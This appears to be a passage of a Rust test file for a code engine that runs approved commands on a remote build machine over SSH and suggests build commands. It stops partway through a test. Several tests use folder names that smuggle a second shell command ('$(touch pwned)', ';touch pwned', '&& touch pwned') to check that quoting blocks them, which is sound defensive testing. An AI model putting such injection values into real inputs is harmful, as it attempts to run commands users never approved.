//! Runs on a build machine (`remote::run`) and run suggestions (`suggest`).
//!
//! A run syncs the project first, then runs the command the person approved in the mirror on a
//! terminal (`pty-req` + `exec "$SHELL" -lc 'cd <mirror> && <command>'`), streams what the
//! terminal prints unchanged, takes typed input and size changes, and stops with `^C` + INT,
//! then KILL after `STOP_GRACE_MS`. Suggestions read the project without following links and
//! execute nothing. Every server is on 127.0.0.1 in this process (`support/ssh_server.rs`).
//! Built with `test-ssh`.
#[path = "support/ssh_server.rs"]
mod ssh_server;

use senko_code_engine::git::{Credentials, Purpose};
use senko_code_engine::progress::{CancelToken, Progress};
use senko_code_engine::remote::{
    self, FolderRunRequest, MAX_RUN_COMMAND_BYTES, MAX_RUN_INPUT_BYTES, RunControls, RunInput,
    RunRequest, RunResult, STOP_GRACE_MS, remote_command, run_controls, run_in_work_folder,
    run_machine, work_folder_command,
};
use senko_code_engine::suggest::{MAX_SUGGESTIONS, suggest};
use senko_code_engine::workspace::{Code, Error};
use serde_json::{Value, json};
use ssh_server::{Event, Options, SshServer, key_from_seed};
use std::fs;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};
use zeroize::Zeroizing;

const SEED: [u8; 32] = [7; 32];
const HOST: [u8; 32] = [0xa1; 32];
const PROJECT: &str = "3b0d1c52-9f8e-4b55-8a41-1d6c2f0e7a90";
const DEVICE: &str = "d2f4a6b8-0c1e-4f3a-9b7d-5e6f7a8b9c0d";
const MACHINE: &str = "6f1c2a8e-0b7d-4a4e-9d55-3f2c9a1b7e10";

struct Seeded(AtomicUsize);

impl Credentials for Seeded {
    fn github_token(&self, _: &str, _: &str, _: Purpose) -> Option<Zeroizing<String>> {
        panic!("a run never asks for the GitHub token")
    }

    fn ssh_seed(&self) -> Option<Zeroizing<[u8; 32]>> {
        self.0.fetch_add(1, Ordering::SeqCst);
        Some(Zeroizing::new(SEED))
    }
}

/// What a run printed and reported, filled from the job's thread.
#[derive(Default, Clone)]
struct Seen {
    out: Arc<Mutex<Vec<u8>>>,
    phases: Arc<Mutex<Vec<String>>>,
}

impl Seen {
    fn out(&self) -> Vec<u8> {
        self.out.lock().unwrap().clone()
    }

    fn text(&self) -> String {
        String::from_utf8_lossy(&self.out()).into_owned()
    }

    /// Waits until the output holds `needle` (at most 20 s).
    fn wait_for(&self, needle: &str) {
        let began = Instant::now();
        while !self.text().contains(needle) {
            assert!(
                began.elapsed() < Duration::from_secs(20),
                "never printed {needle:?}: {:?}",
                self.text()
            );
            std::thread::sleep(Duration::from_millis(10));
        }
    }
}

/// A trusted build machine with a `~/builds` work folder, a project and a state folder.
struct Fixture {
    server: SshServer,
    state: tempfile::TempDir,
    project: tempfile::TempDir,
    seeded: Arc<Seeded>,
    work_folder: String,
}

impl Fixture {
    fn new() -> Fixture {
        let fx = Fixture::untrusted();
        remote::KnownHosts::open(fx.state.path())
            .unwrap()
            .trust("127.0.0.1", fx.server.port, &fx.server.fingerprint())
            .unwrap();
        fx
    }

    fn untrusted() -> Fixture {
        let server = SshServer::start(Options {
            host_seed: HOST,
            authorized: vec![key_from_seed(&SEED).public_key().clone()],
            password_only: false,
        });
        let fx = Fixture {
            server,
            state: tempfile::TempDir::new().unwrap(),
            project: tempfile::TempDir::new().unwrap(),
            seeded: Arc::new(Seeded(AtomicUsize::new(0))),
            work_folder: "~/builds".into(),
        };
        fx.write("a.txt", b"one\n");
        fx
    }

    fn root(&self) -> PathBuf {
        self.project.path().canonicalize().unwrap()
    }

    /// The mirror's real path on the machine.
    fn mirror(&self) -> PathBuf {
        let rest = self.work_folder.strip_prefix("~/").unwrap();
        self.server
            .home()
            .join(rest)
            .join("My-App")
            .canonicalize()
            .unwrap()
    }

    fn write(&self, rel: &str, text: &[u8]) {
        let path = self.project.path().join(rel);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, text).unwrap();
    }

    fn request(&self, command: &str) -> RunRequest {
        serde_json::from_value(self.request_json(command)).unwrap()
    }

    fn request_json(&self, command: &str) -> Value {
        json!({
            "machine": {
                "id": MACHINE, "name": "Test Mac", "host": "127.0.0.1", "port": self.server.port,
                "user": "builder", "workFolder": self.work_folder,
            },
            "mirror": {"projectId": PROJECT, "deviceId": DEVICE, "name": "My App"},
            "command": command,
            "cols": 80,
            "rows": 24,
        })
    }

    /// Runs `command` to its end on this thread.
    fn run(&self, command: &str) -> (Result<RunResult, Error>, Seen) {
        let (_input, controls) = run_controls();
        self.run_with(&self.request(command), controls, &CancelToken::new())
    }

    fn run_with(
        &self,
        request: &RunRequest,
        controls: RunControls,
        cancel: &CancelToken,
    ) -> (Result<RunResult, Error>, Seen) {
        let seen = Seen::default();
        let (out, phases) = (seen.out.clone(), seen.phases.clone());
        let result = run_machine(
            &self.root(),
            request,
            &*self.seeded,
            self.state.path(),
            controls,
            &|bytes: &[u8]| out.lock().unwrap().extend_from_slice(bytes),
            &|p: Progress| {
                let mut phases = phases.lock().unwrap();
                if phases.last() != Some(&p.phase) {
                    phases.push(p.phase);
                }
            },
            cancel,
        );
        (result, seen)
    }

    /// Runs `command` in the work folder, with no project (`run_in_work_folder`).
    fn run_in_folder(&self, command: &str) -> (Result<RunResult, Error>, Seen) {
        let mut request = self.request_json(command);
        request.as_object_mut().unwrap().remove("mirror");
        let request: FolderRunRequest = serde_json::from_value(request).unwrap();
        let (_input, controls) = run_controls();
        let seen = Seen::default();
        let (out, phases) = (seen.out.clone(), seen.phases.clone());
        let result = run_in_work_folder(
            &request,
            &*self.seeded,
            self.state.path(),
            controls,
            &|bytes: &[u8]| out.lock().unwrap().extend_from_slice(bytes),
            &|p: Progress| phases.lock().unwrap().push(p.phase),
            &CancelToken::new(),
        );
        (result, seen)
    }

    /// Starts `command` on a thread of its own; its input, stop flag, what it printed, and the
    /// thread (which answers the result).
    fn spawn(
        self: &Arc<Self>,
        command: &str,
    ) -> (
        RunInput,
        CancelToken,
        Seen,
        std::thread::JoinHandle<Result<RunResult, Error>>,
    ) {
        let (input, controls) = run_controls();
        let cancel = CancelToken::new();
        let seen = Seen::default();
        let (fx, request, stop, shown) = (
            self.clone(),
            self.request(command),
            cancel.clone(),
            seen.clone(),
        );
        let thread = std::thread::spawn(move || {
            let out = shown.out.clone();
            let phases = shown.phases.clone();
            run_machine(
                &fx.root(),
                &request,
                &*fx.seeded,
                fx.state.path(),
                controls,
                &|bytes: &[u8]| out.lock().unwrap().extend_from_slice(bytes),
                &|p: Progress| {
                    let mut phases = phases.lock().unwrap();
                    if phases.last() != Some(&p.phase) {
                        phases.push(p.phase);
                    }
                },
                &stop,
            )
        });
        (input, cancel, seen, thread)
    }
}

fn code_of<T: std::fmt::Debug>(result: &Result<T, Error>) -> Code {
    match result {
        Ok(v) => panic!("expected a failure, got {v:?}"),
        Err(e) => e.code(),
    }
}

/// The requests a run must never make, and the commands it ran.
fn unwanted(server: &SshServer) -> Vec<Event> {
    server
        .events()
        .into_iter()
        .filter(|e| matches!(e, Event::Unwanted(_)))
        .collect()
}

#[test]
fn constants_are_the_plans() {
    assert_eq!(STOP_GRACE_MS, 3_000);
    assert_eq!(MAX_RUN_INPUT_BYTES, 64 << 10);
    assert_eq!(MAX_RUN_COMMAND_BYTES, 32 << 10);
    assert_eq!(MAX_SUGGESTIONS, 16);
}

/// The plan's form, exactly: `exec "$SHELL" -lc 'cd <mirror> && <command>'`, the whole script
/// one single-quoted word, every `'` inside written `'\''` and every `\` written `'\\'` (fish
/// reads `\\` and `\'` as escapes even inside single quotes; outside them POSIX shells and fish
/// read both the same way).
#[test]
fn remote_command_is_the_plans_form() {
    assert_eq!(
        remote_command("/home/me/builds/My-App", "make test").unwrap(),
        r#"exec "$SHELL" -lc 'cd '\''/home/me/builds/My-App'\'' && make test'"#
    );
    assert_eq!(
        remote_command("/srv/it's", "echo 'hi'").unwrap(),
        r#"exec "$SHELL" -lc 'cd '\''/srv/it'\'''\\''\'''\''s'\'' && echo '\''hi'\'''"#
    );
    assert_eq!(
        remote_command(r"/srv/a\b", r"printf %s a\\b").unwrap(),
        r#"exec "$SHELL" -lc 'cd '\''/srv/a'\'''\\''\\''\''b'\'' && printf %s a'\\''\\'b'"#
    );
}

/// A shell word as POSIX shells and fish both read it when it is made only of `'...'` runs and
/// `\'` / `\\` escapes outside them; panics on a `\` inside a single-quoted run (fish would read
/// it as an escape) or anything else outside the quotes.
fn decode_word(word: &str) -> String {
    let mut out = String::new();
    let mut chars = word.chars();
    while let Some(c) = chars.next() {
        match c {
            '\'' => loop {
                match chars.next() {
                    Some('\'') => break,
                    Some('\\') => panic!("a backslash inside single quotes: {word:?}"),
                    Some(c) => out.push(c),
                    None => panic!("an open quote: {word:?}"),
                }
            },
            '\\' => match chars.next() {
                Some(c @ ('\'' | '\\')) => out.push(c),
                other => panic!("an escape other than \\' or \\\\: {other:?} in {word:?}"),
            },
            c => panic!("{c:?} outside the quotes in {word:?}"),
        }
    }
    out
}

/// Every single-quoted run the engine emits, in the line and in the script inside it, holds
/// neither `'` nor `\`, and the line decodes to exactly `cd <mirror> && <command>`: fish, POSIX
/// shells and csh then read the same bytes.
#[test]
fn remote_command_quoted_runs_have_no_quote_or_backslash() {
    let cases = [
        ("/srv/x", "make test"),
        ("/srv/it's", "echo 'hi'"),
        (r"/srv/a\b", r"printf '%s\n' 'a\\b' 'c\' x'\''y"),
        (r"/srv/\'\\'", r"echo \' \\ '\\'"),
        ("/srv/my builds/$(x)", r#"a="b\"c"; echo "$a" \$HOME"#),
    ];
    for (mirror, command) in cases {
        let line = remote_command(mirror, command).unwrap();
        let word = line
            .strip_prefix(r#"exec "$SHELL" -lc "#)
            .unwrap_or_else(|| panic!("{line}"));
        let script = decode_word(word);
        let rest = script.strip_prefix("cd ").unwrap();
        let (mirror_word, tail) = rest.split_once(" && ").unwrap();
        assert_eq!(decode_word(mirror_word), mirror, "{line}");
        assert_eq!(tail, command, "{line}");
    }
}

/// Whatever the mirror's name holds (spaces, `$( )`, backticks, quotes, backslashes, globs,
/// bidi marks), a POSIX shell given the line `cd`s into exactly that folder and runs exactly
/// the person's command, and nothing in the name runs.
#[test]
fn remote_command_survives_a_hostile_mirror_and_keeps_the_command() {
    let base = tempfile::TempDir::new().unwrap();
    let base = base.path().canonicalize().unwrap();
    let names = [
        "my builds",
        "$(touch pwned)",
        "`touch pwned`",
        "it's",
        "a\"b",
        "back\\slash",
        "semi;touch pwned",
        "star*?[x]",
        "dash -rf",
        "bidi\u{202e}txt.sh",
        "'\\''",
        "~tilde",
        "&& touch pwned",
        "$HOME",
        r"end\",
        r"\'\\'",
    ];
    // Shown = run: a command with quotes of every kind, backslashes and a `$` reaches the
    // shell unchanged.
    let command = r#"pwd -P; printf '%s|' "it's" '$HOME' "a\"b" 'x'\''y' 'a\\b' 'c\' "d\\e"; echo"#;
    for name in names {
        let dir = base.join(name);
        fs::create_dir(&dir).unwrap();
        let line = remote_command(dir.to_str().unwrap(), command).unwrap();
        // The login shell sshd hands the line to: sh, and csh where this Mac has it (no fish
        // here; `remote_command_quoted_runs_have_no_quote_or_backslash` covers fish's rule).
        let mut outer = vec![("/bin/sh", "-c")];
        if Path::new("/bin/csh").exists() {
            outer.push(("/bin/csh", "-fc"));
        }
        let mut texts = Vec::new();
        for (shell, flag) in outer {
            let out = std::process::Command::new(shell)
                .arg(flag)
                .arg(&line)
                .current_dir(&base)
                .env_clear()
                .env("SHELL", "/bin/sh")
                .env("HOME", &base)
                .env("PATH", "/usr/bin:/bin")
                .output()
                .unwrap();
            assert!(out.status.success(), "{shell} {name:?}: {out:?}");
            texts.push(String::from_utf8(out.stdout).unwrap());
        }
        assert!(
            texts.windows(2).all(|w| w[0] == w[1]),
            "{name:?}: {texts:?}"
        );
        let text = texts.remove(0);
        let direct = std::process::Command::new("/bin/sh")
            .arg("-c")
            .arg(command)
            .current_dir(&dir)
            .env_clear()
            .env("HOME", &base)
            .env("PATH", "/usr/bin:/bin")
            .output()
            .unwrap();
        assert_eq!(text, String::from_utf8(direct.stdout).unwrap(), "{name:?}");
        assert!(
            text.starts_with(&format!("{}\n", dir.display())),
            "{text:?}"
        );
        assert!(
            text.ends_with("it's|$HOME|a\"b|x'y|a\\\\b|c\\|d\\e|\n"),
            "{text:?}"
        );
        assert!(!base.join("pwned").exists(), "{name:?} ran something");
        assert!(!dir.join("pwned").exists(), "{name:?} ran something");
    }
}

/// What cannot be written safely on one line is refused, never cleaned up: NUL, line breaks,
/// tabs and other control characters (C0, DEL, C1) in the mirror, a mirror that is not
/// absolute, and a command that is empty, has a NUL or is over the cap.
#[test]
fn remote_command_refuses_what_it_cannot_write_safely() {
    for mirror in [
        "",
        "relative/x",
        "~/x",
        "/a\0b",
        "/a\nb",
        "/a\rb",
        "/a\tb",
        "/a\u{1b}b",
        "/a\u{7f}b",
        "/a\u{85}b",
        "/a\u{9b}b",
    ] {
        let refused = remote_command(mirror, "make");
        assert_eq!(code_of(&refused), Code::BadRequest, "{mirror:?}");
    }
    for command in [
        String::new(),
        "a\0b".into(),
        "x".repeat(MAX_RUN_COMMAND_BYTES + 1),
    ] {
        let refused = remote_command("/srv/x", &command);
        assert_eq!(code_of(&refused), Code::BadRequest, "{}", command.len());
    }
    // The person's own command may span lines and hold any other character: it is theirs.
    assert!(remote_command("/srv/x", "make \\\n  test\tall \u{202e}").is_ok());
    assert!(remote_command("/srv/x", &"x".repeat(MAX_RUN_COMMAND_BYTES)).is_ok());
}

/// The plan's test: on a terminal, `printf 'a\nb\n'; exit 3` prints `a\r\nb\r\n` and ends with
/// `{"exit":3}`. One connection: the seed is asked once, a terminal of 80 x 24 is asked for
/// before the command, the command is the plan's line around the mirror's real path, the project
/// was synced first, and no environment, agent, X11 or forwarding request was made.
#[test]
fn remote_run_streams_and_exits() {
    let fx = Fixture::new();
    let command = "printf 'a\\nb\\n'; exit 3";
    let (result, seen) = fx.run(command);
    let result = result.unwrap();
    assert_eq!(seen.out(), b"a\r\nb\r\n", "{:?}", seen.text());
    assert_eq!(result.exit, Some(3));
    assert_eq!(result.signal, None);
    assert_eq!(serde_json::to_value(&result).unwrap(), json!({"exit": 3}));
    assert_eq!(fx.seeded.0.load(Ordering::SeqCst), 1);
    assert_eq!(*seen.phases.lock().unwrap(), ["syncing", "running"]);
    let mirror = fx.mirror();
    assert_eq!(fs::read(mirror.join("a.txt")).unwrap(), b"one\n");
    let line = remote_command(mirror.to_str().unwrap(), command).unwrap();
    assert_eq!(fx.server.commands(), [line]);
    let events = fx.server.events();
    let pty = events
        .iter()
        .position(|e| *e == Event::Pty("xterm-256color".into(), 80, 24))
        .expect("a terminal was asked for");
    let exec = events
        .iter()
        .position(|e| matches!(e, Event::Exec(_)))
        .unwrap();
    assert!(pty < exec, "{events:?}");
    assert!(unwanted(&fx.server).is_empty(), "{events:?}");
}

/// Exit 0 and an exit by a signal the command sent itself.
#[test]
fn exit_zero_and_exit_by_signal() {
    let fx = Fixture::new();
    let (result, _) = fx.run("true");
    assert_eq!(
        serde_json::to_value(result.unwrap()).unwrap(),
        json!({"exit": 0})
    );
    let (result, _) = fx.run("kill -TERM $$");
    let result = result.unwrap();
    assert_eq!(
        serde_json::to_value(&result).unwrap(),
        json!({"exit": null, "signal": "TERM"})
    );
}

/// The plan's test: a local edit is visible to `cat` in the run, also a later one.
#[test]
fn run_syncs_first() {
    let fx = Fixture::new();
    fx.write("note.txt", b"edited\n");
    let (result, seen) = fx.run("cat note.txt");
    assert_eq!(result.unwrap().exit, Some(0));
    assert_eq!(seen.out(), b"edited\r\n");
    fx.write("note.txt", b"again\n");
    let (_, seen) = fx.run("cat note.txt");
    assert_eq!(seen.out(), b"again\r\n");
}

/// The plan's test: a command that ignores INT gets `^C` and INT, and KILL after the grace;
/// the run ends within `STOP_GRACE_MS + 1000` of the stop, as KILL or with the channel closed.
/// One that does not ignore it ends at once, as INT or exit 130.
#[test]
fn stop_sends_sigint_then_kills() {
    let fx = Arc::new(Fixture::new());
    let (_input, cancel, seen, thread) = fx.spawn("trap '' INT; echo ready; sleep 60");
    seen.wait_for("ready");
    let stopped = Instant::now();
    cancel.cancel();
    let result = thread.join().unwrap().unwrap();
    let took = stopped.elapsed();
    assert!(
        took < Duration::from_millis(STOP_GRACE_MS + 1000),
        "{took:?}"
    );
    assert!(
        took >= Duration::from_millis(STOP_GRACE_MS - 200),
        "KILL before the grace: {took:?}"
    );
    assert!(
        result.signal.as_deref() == Some("KILL")
            || (result.exit.is_none() && result.signal.is_none()),
        "{result:?}"
    );
    let signals: Vec<Event> = fx
        .server
        .events()
        .into_iter()
        .filter(|e| matches!(e, Event::Signal(_)))
        .collect();
    assert_eq!(
        signals,
        [Event::Signal("INT".into()), Event::Signal("KILL".into())]
    );
    // The ^C went to the terminal (it echoes it).
    assert!(seen.text().contains("^C"), "{:?}", seen.text());

    let (_input, cancel, seen, thread) = fx.spawn("echo ready; sleep 60");
    seen.wait_for("ready");
    let stopped = Instant::now();
    cancel.cancel();
    let result = thread.join().unwrap().unwrap();
    assert!(
        stopped.elapsed() < Duration::from_secs(1),
        "{:?}",
        stopped.elapsed()
    );
    assert!(
        result.signal.as_deref() == Some("INT") || result.exit == Some(130),
        "{result:?}"
    );
}

/// A stop before the command started (while connecting or syncing) is "cancelled", and
/// nothing runs.
#[test]
fn stop_before_the_command_runs_nothing() {
    let fx = Fixture::new();
    let (_input, controls) = run_controls();
    let cancel = CancelToken::new();
    cancel.cancel();
    let (result, _) = fx.run_with(&fx.request("touch ran"), controls, &cancel);
    assert_eq!(code_of(&result), Code::Cancelled);
    assert!(fx.server.commands().is_empty());
}

/// The plan's test: the TCP connection drops mid-output → `network`, with the output so far
/// kept.
#[test]
fn connection_lost_mid_run() {
    let fx = Arc::new(Fixture::new());
    let (_input, _cancel, seen, thread) = fx.spawn("echo started; sleep 30");
    seen.wait_for("started");
    let cut = Instant::now();
    fx.server.cut();
    let result = thread.join().unwrap();
    assert_eq!(code_of(&result), Code::Network);
    assert!(
        cut.elapsed() < Duration::from_secs(5),
        "{:?}",
        cut.elapsed()
    );
    assert_eq!(seen.out(), b"started\r\n");
}

/// The plan's test: a work folder `~/my builds` runs `pwd` in the mirror and prints its path;
/// also a work folder with `$( )` and quotes in it, which runs nothing of its own.
#[test]
fn mirror_with_spaces_is_quoted() {
    for folder in ["~/my builds", "~/a $(touch pwned) 'q' `touch pwned`"] {
        let mut fx = Fixture::new();
        fx.work_folder = folder.into();
        let (result, seen) = fx.run("pwd -P");
        assert_eq!(result.unwrap().exit, Some(0), "{folder}: {:?}", seen.text());
        assert_eq!(
            seen.text(),
            format!("{}\r\n", fx.mirror().display()),
            "{folder}"
        );
        let home = fx.server.home().to_path_buf();
        assert!(!home.join("pwned").exists());
        assert!(!fx.mirror().join("pwned").exists());
    }
}

/// Bytes the machine prints reach the host unchanged: escape sequences, bytes that are not
/// UTF-8, a NUL.
#[test]
fn output_is_passed_through_unchanged() {
    let fx = Fixture::new();
    let (result, seen) = fx.run(r"printf '\033[31mred\033[0m\377\000end\n'");
    assert_eq!(result.unwrap().exit, Some(0));
    assert_eq!(seen.out(), b"\x1b[31mred\x1b[0m\xff\x00end\r\n");
}

/// Typed input reaches the command (Return is `\r` on a terminal).
#[test]
fn input_reaches_the_command() {
    let fx = Arc::new(Fixture::new());
    let (input, _cancel, seen, thread) = fx.spawn("echo ready; read line; echo \"got:$line\"");
    seen.wait_for("ready");
    input.send(b"hello\r").unwrap();
    let result = thread.join().unwrap().unwrap();
    assert_eq!(result.exit, Some(0));
    assert!(seen.text().contains("got:hello\r\n"), "{:?}", seen.text());
    // After the end, input goes nowhere and is no error.
    input.send(b"late").unwrap();
    input.resize(10, 10).unwrap();
}

/// The terminal starts at the requested size, and a resize reaches it.
#[test]
fn resize_reaches_the_terminal() {
    let fx = Arc::new(Fixture::new());
    let (input, _cancel, seen, thread) = fx.spawn("stty size; echo ready; read x; stty size");
    seen.wait_for("ready");
    input.resize(100, 30).unwrap();
    input.send(b"\r").unwrap();
    let result = thread.join().unwrap().unwrap();
    assert_eq!(result.exit, Some(0));
    let text = seen.text();
    assert!(text.starts_with("24 80\r\n"), "{text:?}");
    assert!(text.ends_with("30 100\r\n"), "{text:?}");
    assert!(
        fx.server.events().contains(&Event::WindowChange(100, 30)),
        "{:?}",
        fx.server.events()
    );
}

/// Input and sizes are checked, and a command that does not read its input fills a bounded
/// queue (`limit`) instead of memory.
#[test]
fn controls_are_checked_and_bounded() {
    let (input, controls) = run_controls();
    assert_eq!(
        code_of(&input.send(&vec![b'x'; MAX_RUN_INPUT_BYTES + 1])),
        Code::BadRequest
    );
    for (cols, rows) in [(0, 24), (501, 24), (80, 0), (80, 301)] {
        assert_eq!(
            code_of(&input.resize(cols, rows)),
            Code::BadRequest,
            "{cols}x{rows}"
        );
    }
    input.resize(500, 300).unwrap();
    input.send(b"").unwrap();
    let mut limited = false;
    for _ in 0..1000 {
        match input.send(&vec![b'y'; MAX_RUN_INPUT_BYTES]) {
            Ok(()) => {}
            Err(e) => {
                assert_eq!(e.code(), Code::Limit);
                limited = true;
                break;
            }
        }
    }
    assert!(limited, "the queue never filled");
    drop(controls);
    // Nobody reads any more (the run ended): dropped, no error.
    input.send(b"x").unwrap();
}

/// A request that breaks the rules is refused before anything connects: an empty command, a
/// NUL, a size out of range, an unknown field, a bad machine or mirror.
#[test]
fn bad_requests_connect_nothing() {
    let fx = Fixture::new();
    let mut bad = Vec::new();
    for command in ["", "a\0b"] {
        bad.push(fx.request_json(command));
    }
    for (cols, rows) in [(0, 24), (501, 24), (80, 0), (80, 301)] {
        let mut r = fx.request_json("true");
        r["cols"] = json!(cols);
        r["rows"] = json!(rows);
        bad.push(r);
    }
    let mut r = fx.request_json("true");
    r["machine"]["workFolder"] = json!("~/");
    bad.push(r);
    let mut r = fx.request_json("true");
    r["mirror"]["projectId"] = json!("../x");
    bad.push(r);
    let mut r = fx.request_json("x".repeat(MAX_RUN_COMMAND_BYTES + 1).as_str());
    r["cols"] = json!(80);
    bad.push(r);
    for request in bad {
        let request: RunRequest = serde_json::from_value(request).unwrap();
        let (_input, controls) = run_controls();
        let (result, _) = fx.run_with(&request, controls, &CancelToken::new());
        assert_eq!(code_of(&result), Code::BadRequest);
        assert_eq!(code_of(&request.check()), Code::BadRequest);
    }
    let mut r = fx.request_json("true");
    r["env"] = json!({"GH_TOKEN": "x"});
    assert!(serde_json::from_value::<RunRequest>(r).is_err());
    let mut r = fx.request_json("true");
    r["cols"] = json!(70_000);
    assert!(serde_json::from_value::<RunRequest>(r).is_err());
    assert!(fx.server.events().is_empty(), "{:?}", fx.server.events());
    assert_eq!(fx.seeded.0.load(Ordering::SeqCst), 0);
}

/// An unpinned machine: `hostKeyUnknown`, the seed never asked, nothing synced or run.
#[test]
fn unknown_host_runs_nothing() {
    let fx = Fixture::untrusted();
    let (result, seen) = fx.run("touch ran");
    match result {
        Err(Error::Detailed { code, detail, .. }) => {
            assert_eq!(code, Code::HostKeyUnknown);
            assert_eq!(detail["fingerprint"], json!(fx.server.fingerprint()));
        }
        other => panic!("{other:?}"),
    }
    assert_eq!(fx.seeded.0.load(Ordering::SeqCst), 0);
    assert!(!fx.server.saw_auth());
    assert!(fx.server.commands().is_empty());
    assert!(fx.server.sftp_ops().is_empty());
    assert!(seen.out().is_empty());
}

/// A sync that fails (another project's mirror at the place) runs nothing.
#[test]
fn failed_sync_runs_nothing() {
    let fx = Fixture::new();
    let place = fx.server.home().join("builds/My-App");
    fs::create_dir_all(&place).unwrap();
    fs::write(place.join("mine.txt"), b"the person's\n").unwrap();
    let (result, _) = fx.run("touch ran");
    assert_eq!(code_of(&result), Code::NotMirror);
    assert!(fx.server.commands().is_empty());
}

// --- A run with no project (`SE_SSH_RUN`) --------------------------------------------------

/// A chat's run: in the work folder (made when it is not there), nothing synced, the command
/// byte for byte, the exit status back.
#[test]
fn folder_run_runs_in_the_work_folder_and_syncs_nothing() {
    let fx = Fixture::new();
    let command = "pwd; echo done; exit 4";
    let (result, seen) = fx.run_in_folder(command);
    assert_eq!(result.unwrap().exit, Some(4));
    let folder = fx.server.home().join("builds").canonicalize().unwrap();
    let text = seen.text();
    assert!(text.contains(folder.to_str().unwrap()), "{text:?}");
    assert!(text.contains("done"), "{text:?}");
    assert_eq!(*seen.phases.lock().unwrap(), ["running"]);
    assert!(fx.server.sftp_ops().is_empty());
    assert!(!folder.join("My-App").exists());
    let line = work_folder_command(folder.to_str().unwrap(), command).unwrap();
    assert_eq!(fx.server.commands().last(), Some(&line));
    assert!(unwanted(&fx.server).is_empty());
}

/// An unpinned machine runs nothing; a bad request connects nothing.
#[test]
fn folder_run_refusals() {
    let fx = Fixture::untrusted();
    let (result, _) = fx.run_in_folder("touch ran");
    assert_eq!(code_of(&result), Code::HostKeyUnknown);
    assert_eq!(fx.seeded.0.load(Ordering::SeqCst), 0);
    assert!(fx.server.commands().is_empty());

    let fx = Fixture::new();
    for command in ["", " \n", "a\0b"] {
        let (result, _) = fx.run_in_folder(command);
        assert_eq!(code_of(&result), Code::BadRequest, "{command:?}");
    }
    assert!(!fx.server.saw_auth());
    assert_eq!(
        work_folder_command("builds", "true").unwrap_err().code(),
        Code::BadRequest
    );
    let line = work_folder_command("/srv/it's here", "make").unwrap();
    assert!(line.starts_with("exec \"$SHELL\" -lc '"), "{line}");
    assert_eq!(
        decode_word(line.strip_prefix("exec \"$SHELL\" -lc ").unwrap()),
        "mkdir -p '/srv/it'\\''s here' && cd '/srv/it'\\''s here' && make"
    );
}

// --- Suggestions ---------------------------------------------------------------------------

fn write_at(root: &Path, rel: &str, text: &[u8]) {
    let path = root.join(rel);
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    fs::write(path, text).unwrap();
}

fn commands_of(suggestions: &Value) -> Vec<(String, String, bool)> {
    suggestions
        .as_array()
        .unwrap()
        .iter()
        .map(|s| {
            (
                s["command"].as_str().unwrap().to_string(),
                s["target"].as_str().unwrap().to_string(),
                s["needsEdit"].as_bool().unwrap(),
            )
        })
        .collect()
}

fn suggestions(root: &Path) -> Value {
    serde_json::to_value(suggest(&root.canonicalize().unwrap()).unwrap()).unwrap()
}

/// The plan's test: an Xcode project with a shared scheme, a Gradle wrapper in `src/android`,
/// a `Cargo.toml` and a `package.json` with `test` and `lint` give these suggestions; an empty
/// project gives `[]`.
#[test]
fn suggest_reads_project() {
    let dir = tempfile::TempDir::new().unwrap();
    let root = dir.path();
    write_at(
        root,
        "Senko.xcodeproj/xcshareddata/xcschemes/Senko.xcscheme",
        b"<Scheme/>\n",
    );
    write_at(root, "Senko.xcodeproj/project.pbxproj", b"// !$*UTF8*$!\n");
    write_at(root, "src/android/gradlew", b"#!/bin/sh\n");
    write_at(root, "Cargo.toml", b"[package]\nname = \"x\"\n");
    write_at(
        root,
        "package.json",
        br#"{"name":"x","scripts":{"test":"jest","lint":"eslint ."}}"#,
    );
    let all = suggestions(root);
    let commands = commands_of(&all);
    for expected in [
        (
            "xcodebuild test -project Senko.xcodeproj -scheme Senko -destination 'platform=iOS Simulator,name=<simulator>'",
            "machine",
            true,
        ),
        (
            "./src/android/gradlew -p src/android test",
            "machine",
            false,
        ),
        ("cargo test", "device", false),
        ("npm run test", "device", false),
        ("npm run lint", "device", false),
    ] {
        let expected = (expected.0.to_string(), expected.1.to_string(), expected.2);
        assert!(commands.contains(&expected), "{expected:?} in {commands:?}");
    }
    assert_eq!(commands.len(), 5, "{commands:?}");
    for s in all.as_array().unwrap() {
        let mut keys: Vec<&String> = s.as_object().unwrap().keys().collect();
        keys.sort();
        assert_eq!(
            keys,
            ["command", "kind", "name", "needsEdit", "target", "title"]
        );
    }
    assert!(!all.to_string().contains("jest") && !all.to_string().contains("eslint"));

    let empty = tempfile::TempDir::new().unwrap();
    assert_eq!(suggestions(empty.path()), json!([]));
}

/// A root Gradle wrapper, a nested Xcode project with a scheme name that needs quoting, and a
/// Makefile's usual targets.
#[test]
fn suggest_other_layouts() {
    let dir = tempfile::TempDir::new().unwrap();
    let root = dir.path();
    write_at(root, "gradlew", b"#!/bin/sh\n");
    write_at(
        root,
        "src/ios/My App.xcodeproj/xcshareddata/xcschemes/My App.xcscheme",
        b"<Scheme/>\n",
    );
    write_at(
        root,
        "Makefile",
        b"CC=cc\ntest: build\n\t./run-tests\nlint:\n\tlint .\ninstall:\n\tcp x /usr\n.PHONY: test\n",
    );
    let commands = commands_of(&suggestions(root));
    for expected in [
        ("./gradlew test", "machine", false),
        (
            "xcodebuild test -project 'src/ios/My App.xcodeproj' -scheme 'My App' -destination 'platform=iOS Simulator,name=<simulator>'",
            "machine",
            true,
        ),
        ("make test", "device", false),
        ("make lint", "device", false),
    ] {
        let expected = (expected.0.to_string(), expected.1.to_string(), expected.2);
        assert!(commands.contains(&expected), "{expected:?} in {commands:?}");
    }
    assert_eq!(commands.len(), 4, "{commands:?}");
}

/// The project is hostile: suggestions never follow a link, never read a file over the cap or
/// one that is not a regular file, never carry a name a shell could read as more than a word
/// (or one with invisible characters), never carry a script's body, stop at the cap, skip
/// hidden and vendored folders, and execute nothing.
#[test]
fn suggest_is_safe_in_a_hostile_project() {
    let outside = tempfile::TempDir::new().unwrap();
    write_at(
        outside.path(),
        "package.json",
        br#"{"scripts":{"outside":"x"}}"#,
    );
    write_at(
        outside.path(),
        "x.xcodeproj/xcshareddata/xcschemes/Out.xcscheme",
        b"",
    );
    write_at(outside.path(), "gradlew", b"#!/bin/sh\n");
    let marker = outside.path().join("ran");

    // Links: package.json, Cargo.toml, an .xcodeproj, its schemes folder, a folder on the way
    // to a gradlew, gradlew itself.
    let dir = tempfile::TempDir::new().unwrap();
    let root = dir.path();
